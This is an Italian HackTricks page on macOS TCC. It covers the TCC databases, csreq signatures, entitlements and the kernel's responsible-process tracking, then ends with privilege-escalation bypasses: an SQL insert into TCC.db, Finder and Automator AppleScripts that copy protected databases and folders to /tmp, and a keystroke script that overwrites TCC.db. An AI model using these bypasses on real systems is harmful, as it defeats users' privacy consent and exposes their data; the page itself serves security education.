# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Informazioni di base**

**TCC (Trasparenza, consenso e controllo)** è un protocollo di sicurezza che regola le autorizzazioni delle applicazioni. Il suo ruolo principale è proteggere funzionalità sensibili come **servizi di localizzazione, contatti, foto, microfono, fotocamera, accessibilità e accesso completo al disco**. Richiedendo il consenso esplicito dell'utente prima di concedere alle applicazioni l'accesso a questi elementi, TCC rafforza la privacy e il controllo degli utenti sui propri dati.

Gli utenti incontrano TCC quando le applicazioni richiedono l'accesso a funzionalità protette. In questi casi compare una richiesta che consente di **approvare o negare l'accesso**. Inoltre, TCC consente di concedere l'accesso a file specifici tramite azioni dirette dell'utente, come **trascinare e rilasciare file in un'applicazione**, assicurando che le applicazioni possano accedere solo a ciò che è stato esplicitamente autorizzato.

![Un esempio di richiesta TCC](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** è gestito dal **daemon** situato in `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` e configurato in `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (che registra il servizio mach `com.apple.tccd.system`).

Per ogni utente che ha effettuato l'accesso è in esecuzione un'istanza di **tccd in modalità utente**, definita in `/System/Library/LaunchAgents/com.apple.tccd.plist`, che registra i servizi mach `com.apple.tccd` e `com.apple.usernotifications.delegate.com.apple.tccd`.

Qui puoi vedere tccd in esecuzione sia come utente di sistema sia come utente:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Le autorizzazioni vengono **ereditate dall'applicazione padre** e le **autorizzazioni** vengono **tracciate** in base al **Bundle ID** e al **Developer ID**.

### <span class="translation-source-anchor" id="tcc-databases"></span>Database TCC

Le autorizzazioni e i rifiuti vengono quindi memorizzati in alcuni database TCC:

- Il database di sistema in **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Questo database è **protetto da SIP**, quindi solo un bypass di SIP può scrivervi.
- Il database TCC dell'utente **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** contiene le preferenze specifiche dell'utente.
  - Questo database è protetto: solo i processi con privilegi TCC elevati, come Full Disk Access, possono scrivervi (ma non è protetto da SIP).

> [!WARNING]
> I database precedenti sono anche **protetti da TCC contro l'accesso in lettura**. Quindi **non potrai leggere** il database TCC del tuo utente ordinario, a meno che la lettura non avvenga tramite un processo con privilegi TCC.
>
> Ricorda, però, che un processo con questi privilegi elevati (come **FDA** o **`kTCCServiceEndpointSecurityClient`**) potrà scrivere nel database TCC degli utenti.

- Esiste un **terzo** database TCC in **`/var/db/locationd/clients.plist`** che indica i client autorizzati ad **accedere ai servizi di localizzazione**.
- **`/Library/Application Support/com.apple.TCC/REG.db`** registra i percorsi dei database TCC. Un database utente collocato appositamente potrebbe essere rifiutato se non è registrato; conoscere questo percorso, da solo, non concede l'accesso a nessuno dei due database.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** contiene le decisioni gestite di Privacy Preferences Policy Control (PPPC). Controllalo quando un'app dispone di un'autorizzazione gestita che non compare nelle normali righe di `access`.<sup>[[7]](#references)</sup>
- Il file **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`**, protetto da SIP (ma leggibile da chiunque), è una lista delle applicazioni che richiedono un'eccezione TCC.

> [!TIP]
> Il database TCC in **iOS** si trova in **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> L'**interfaccia utente del centro notifiche** può apportare **modifiche al database TCC di sistema**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Tuttavia, gli utenti possono **reimpostare le regole** con l'utilità da riga di comando **`tccutil`**; non dispone di un'operazione di interrogazione documentata.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Interrogare i database

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Consultando entrambi i database puoi verificare quali permessi un'app ha ottenuto, quali le sono stati negati e quali non ha ancora richiesto (in quest'ultimo caso, li richiederà).

- **`service`** è la rappresentazione sotto forma di stringa del **permesso** TCC
- **`client`** è il **bundle ID** o il **percorso del file binario** a cui si riferiscono i permessi
- **`client_type`** indica se si tratta di un Bundle Identifier(0) o di un percorso assoluto(1)

<details>

<summary>Come eseguirlo se è un percorso assoluto</summary>

Basta eseguire **`launctl load you_bin.plist`**, con un plist come questo:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** può avere valori diversi: denied(0), unknown(1), allowed(2) o limited(3).
- **`auth_reason`** può assumere i seguenti valori: Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12)
- Il campo **csreq** indica come verificare il binario da eseguire e a cui concedere le autorizzazioni TCC:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Per ulteriori informazioni sugli **altri campi** della tabella [**consulta questo post del blog**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Puoi anche controllare le **autorizzazioni già concesse** alle app in `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Gli utenti possono **reimpostare** le regole usando **`tccutil`**, ma devono esaminare i database per verificare le autorizzazioni concesse.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Reimpostare le autorizzazioni TCC

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Identificare le autorizzazioni del mittente e del destinatario per Apple Events

Un'autorizzazione per l'Automazione è una decisione **dal mittente al destinatario**, non un permesso di controllare tutte le app. Se hai accesso al database dell'utente, elenca le coppie mittente/destinatario autorizzate prima di provare i flussi di lavoro di [Apple Events](macos-apple-events.md) o Finder descritti di seguito. `csreq` identifica il mittente e `indirect_object_code_identity` identifica il destinatario; decodifica ciascun blob non nullo con il metodo `csreq` descritto sopra.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>Controlli della firma di TCC

Il **database** di TCC memorizza il **Bundle ID** dell'applicazione, ma **memorizza** anche **informazioni** sulla **firma** per **assicurarsi** che l'app che richiede di utilizzare un'autorizzazione sia quella corretta.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Pertanto, altre applicazioni con lo stesso nome e lo stesso bundle ID non potranno accedere alle autorizzazioni concesse ad altre app.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlement e autorizzazioni TCC

Un'autorizzazione TCC non supera le restrizioni di **App Sandbox**. Un client della fotocamera in sandbox ha bisogno di `com.apple.security.device.camera`; Apple rende disponibile questa funzionalità anche per le app che usano Hardened Runtime. Nessuno dei due entitlement elimina la richiesta separata di consenso dell'utente. Non considerare l'entitlement della sandbox un prerequisito assoluto per ogni processo non in sandbox. Se una richiesta non riesce, controlla sia gli entitlement dell'eseguibile sia l'app responsabile.<sup>[[8]](#references)[[9]](#references)</sup>

Tieni presente che gli entitlement sono file plist e fanno parte della firma del codice, nella quale vengono ulteriormente sottoposti ad hashing tramite slot speciali. Possono essere interrogati dal codice del kernel oppure dal codice in modalità utente mediante `csops(#169)` o `csops_audittoken(#170)`.

Tuttavia, per **accedere** a **determinate cartelle dell'utente**, come `~/Desktop`, `~/Downloads` e `~/Documents`, le app **non hanno bisogno** di **entitlement** specifici. Il sistema gestirà l'accesso in modo trasparente e **chiederà il consenso all'utente** quando necessario.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Le app di Apple **non generano richieste di consenso**. Contengono **diritti già concessi** nell'elenco dei loro **entitlement**: questo significa che **non genereranno mai una finestra popup** e **non** compariranno in nessuno dei **database TCC.** Per esempio:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Questo eviterà che Calendar chieda all'utente di accedere ai promemoria, al calendario e alla rubrica.

> [!TIP]
> Oltre alla documentazione ufficiale sugli entitlement, è possibile trovare **informazioni interessanti sugli entitlement in** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Alcuni permessi TCC sono: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Non esiste un elenco pubblico che li definisca tutti, ma puoi consultare questo [**elenco di quelli noti**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Percorsi sensibili non protetti

- $HOME (la directory stessa)
- $HOME/.ssh, $HOME/.aws, ecc.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Intenzione dell'utente / com.apple.macl

Come accennato in precedenza, è possibile **concedere a un'app l'accesso a un file trascinandolo\&rilasciandolo sull'app**. Questo accesso non sarà indicato in alcun database TCC, ma sarà registrato come **attributo esteso** **del file**. Questo attributo **memorizzerà l'UUID** dell'app autorizzata:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> È curioso che l'attributo **`com.apple.macl`** sia gestito dalla **Sandbox**, non da tccd.
>
> Tieni inoltre presente che, se sposti su un altro computer un file che autorizza l'UUID di un'app presente sul tuo computer, non concederà l'accesso a quell'app, perché la stessa app avrà UID diversi.

L'attributo esteso `com.apple.macl` **non può essere rimosso** come gli altri attributi estesi, perché è **protetto da SIP**. Tuttavia, come [**spiegato in questo articolo**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), è possibile disabilitarlo **comprimendo** il file in un archivio ZIP, **eliminando** il file e poi **estraendolo** dall'archivio.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>Meccanismo del processo responsabile di XNU

In macOS/iOS, il meccanismo del **processo responsabile** è una funzionalità di sicurezza fondamentale usata dal framework **TCC (Transparency, Consent, and Control)** e da altri sistemi di sicurezza per individuare quale processo sia, in ultima analisi, responsabile di un'azione, anche attraverso catene di processi figli.

Quando TCC verifica i permessi (ad esempio, per fotocamera, microfono o posizione), non controlla sempre il processo che effettua direttamente la richiesta. Controlla invece il **processo responsabile**, in genere l'applicazione con interfaccia grafica che ha avviato l'azione, anche se la richiesta effettiva proviene da un processo ausiliario o da un daemon.

Per identificare l'app a cui viene effettivamente attribuita una richiesta, acquisisci in streaming i messaggi `AttributionChain` di TCC mentre attivi l'operazione protetta. È più affidabile che concedere un'autorizzazione all'eseguibile ausiliario solo perché è stato lui a effettuare la chiamata API. Confronta l'identità riportata con il bundle ID o il percorso e con il requisito di firma nella riga `access` pertinente.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Come viene impostato il processo responsabile</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Campi della struttura del processo

Ogni processo in XNU mantiene due identificatori UUID fondamentali:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: l'UUID del processo stesso (dal comando di caricamento `LC_UUID` del suo binario Mach-O)
- **`p_responsible_pid`**: il PID del processo responsabile
- **`p_responsible_uuid`**: l'UUID del processo responsabile (rimane disponibile anche dopo la terminazione del processo)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Come viene impostato il processo responsabile

1. **Durante la creazione del processo (Fork)**

Quando un nuovo processo viene creato tramite `fork()` o `posix_spawn()`, il processo responsabile viene ereditato dal processo padre (la syscall `exec()` riutilizza la struttura `proc` esistente, quindi questo passaggio non viene ripetuto in quel caso):

**Posizione**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Punti chiave:**
- I processi figli **ereditano** il `p_responsible_pid` del processo padre
- Questo crea una **catena di responsabilità** lungo la gerarchia dei processi
- Il processo responsabile punta generalmente all'applicazione GUI originale

2. **La funzione principale: `proc_set_responsible_pid()`**

**Posizione**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Cosa fa questa funzione:**
1. **Imposta il PID responsabile** nel processo di destinazione
2. **Cerca il processo responsabile** usando `proc_find()` (incrementa il conteggio dei riferimenti)
3. **Copia l'UUID** dal campo `p_uuid` del processo responsabile al campo `p_responsible_uuid` del processo di destinazione
4. **Rilascia il riferimento** con `proc_rele()` (decrementa il conteggio dei riferimenti)

3. **Perché memorizzare sia il PID sia l'UUID?**

L'approccio che memorizza entrambi risolve un problema critico:

| Campo | Scopo | Problema | Soluzione |
|-------|---------|---------|----------|
| `p_responsible_pid` | Individuazione rapida del processo corrente | Il PID può essere riutilizzato dopo la terminazione del processo | Usato per individuare il processo attivo |
| `p_responsible_uuid` | Identificazione persistente | Rimane valido dopo la terminazione del processo | Usato per i controlli di sicurezza e l'auditing |

**Il problema**: se il processo responsabile termina prima del processo figlio, il PID potrebbe essere riutilizzato e assegnato a un processo completamente diverso.

**La soluzione**: l'UUID è immutabile e identifica in modo univoco lo specifico binario responsabile, anche dopo la sua terminazione.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Flusso di creazione del processo

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Origine dell'UUID: comando di caricamento LC_UUID

L'UUID memorizzato in `p_uuid` proviene dal **comando di caricamento `LC_UUID` dell'eseguibile Mach-O**:

1. **Al momento della compilazione**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Tempo di esecuzione**

**Posizione**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Memorizzato nella struttura del processo**

**Posizione**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Posizione**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>Escalation dei privilegi TCC e bypass

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Inserimento in TCC

Se a un certo punto riesci a ottenere accesso in scrittura a un database TCC, puoi usare qualcosa come il seguente esempio per aggiungere una voce (rimuovi i commenti):

<details>

<summary>Esempio di inserimento in TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>Payload TCC

Se sei riuscito ad accedere a un'app con alcune autorizzazioni TCC, consulta la seguente pagina con i payload TCC per sfruttarle:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Scopri di più sugli Apple Events in:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Automation (Finder) per FDA\*

Il nome TCC dell'autorizzazione Automation è: **`kTCCServiceAppleEvents`**\
Questa specifica autorizzazione TCC indica anche l'**applicazione che può essere gestita** all'interno del database TCC (quindi l'autorizzazione non consente di gestire qualsiasi cosa).

**Finder** è un'applicazione che **ha sempre FDA** (anche se non compare nell'interfaccia utente), quindi, se disponi dei privilegi di **Automation** su Finder, puoi sfruttarli per **fargli eseguire alcune azioni**.\
In questo caso, la tua app avrebbe bisogno dell'autorizzazione **`kTCCServiceAppleEvents`** su **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Una variante di scrittura segnalata, quando è disponibile un percorso di Automazione verso Finder, consiste nel far sì che Finder **rinomini la directory `com.apple.TCC` dell'utente**. Il database nel percorso rinominato veniva quindi copiato in una directory di staging, modificato lì, ricopiato nella posizione originale e infine veniva ripristinato il nome della directory. La nuova riga `kTCCServiceAppleEvents` deve identificare **sia** il binario mittente sia Finder, inclusi i rispettivi requisiti di firma del codice; autorizzare un mittente senza l'identità del destinatario non è equivalente. Questa tecnica dipende dal percorso, quindi verificala sulla versione di macOS di destinazione anziché presumere che la sola Automazione di Finder consenta scritture arbitrarie nel database.<sup>[[11]](#references)</sup>

> [!WARNING]
> Con questa autorizzazione potrai **chiedere a Finder di accedere alle cartelle soggette a restrizioni TCC** e di fornirti i file, ma, per quanto ne so, **non potrai far eseguire a Finder codice arbitrario** per sfruttare appieno il suo accesso FDA.
>
> Pertanto, non potrai sfruttare tutte le capacità offerte da FDA.

Questo è il prompt TCC per ottenere i privilegi di Automazione su Finder:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Nota che, poiché l'app **Automator** dispone dell'autorizzazione TCC **`kTCCServiceAppleEvents`**, può **controllare qualsiasi app**, come Finder. Quindi, disponendo dell'autorizzazione a controllare Automator, potresti controllare anche **Finder** con un codice come quello qui sotto:

<details>

<summary>Ottieni una shell all'interno di Automator</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

Lo stesso accade con l’**app Script Editor,** che può controllare Finder, ma non è possibile costringerla a eseguire uno script tramite un AppleScript.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Da Automation (SE) ad alcune cartelle protette da TCC

**System Events può creare Folder Actions e le Folder Actions possono accedere ad alcune cartelle protette da TCC** (Desktop, Documents e Downloads), quindi uno script come il seguente può essere usato per sfruttare questo comportamento:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Automazione (SE) + Accessibilità per ottenere FDA

L'automazione su **`System Events`** + l'accessibilità (tramite `kTCCServicePostEvent` e `kTCCServiceAccessibility`) consentono di inviare **pressioni di tasti ai processi**. In questo modo si potrebbe sfruttare Finder per modificare il TCC.db dell'utente o concedere FDA a un'app arbitraria (anche se potrebbe essere richiesta una password).

Esempio di sovrascrittura del TCC.db dell'utente tramite Finder:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

